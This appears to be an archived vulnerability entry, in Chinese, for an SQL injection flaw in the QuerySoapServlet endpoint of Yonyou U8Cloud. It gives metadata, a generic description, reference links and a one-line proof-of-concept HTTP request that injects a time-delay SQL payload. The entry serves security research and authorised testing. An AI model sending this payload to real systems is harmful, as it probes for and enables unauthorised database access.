---
title: 用友 U8Cloud QuerySoapServlet SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友U8+
published: '2025-01-07'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/4990b440-5745-47d1-be5a-8c389269bd6d
biupoc_url: https://poc.biu.life/ti/lbF1KmgV6FRhh_C2Tb0Pjfja8qU5K4B6AzxfaWfvLyq4XvcTIBLS2b6oDWFTi2bwnZzTnN_bhwEhqUavDb-KVEFuWYtsMcxR
references:
- https://mrxn.net/jswz/yonyou-u8cloud-QuerySoapServlet-sqli.html
- https://www.secevery.com/toBugInfo?id=1876583278414970882
- https://www.cnblogs.com/0day-li/p/19007070
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# 用友 U8Cloud QuerySoapServlet SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lbF1KmgV6FRhh_C2Tb0Pjfja8qU5K4B6AzxfaWfvLyq4XvcTIBLS2b6oDWFTi2bwnZzTnN_bhwEhqUavDb-KVEFuWYtsMcxR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友U8+
- **收录日期**：2025-01-07
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /service/~uapqe/nc.bs.pub.querymodel.soap.QuerySoapServlet?dsn=1&queryid=1%27%3b%57%41%49%54%46%4f%52%10%44%45%4c%41%59%10%27%30%3a%30%3a%35%27-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_用友-u8cloud-querysoapservlet-sql注入漏洞.http`](../../pocs/2025/2025_用友-u8cloud-querysoapservlet-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/4990b440-5745-47d1-be5a-8c389269bd6d
- https://mrxn.net/jswz/yonyou-u8cloud-QuerySoapServlet-sqli.html
- https://www.secevery.com/toBugInfo?id=1876583278414970882
- https://www.cnblogs.com/0day-li/p/19007070
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
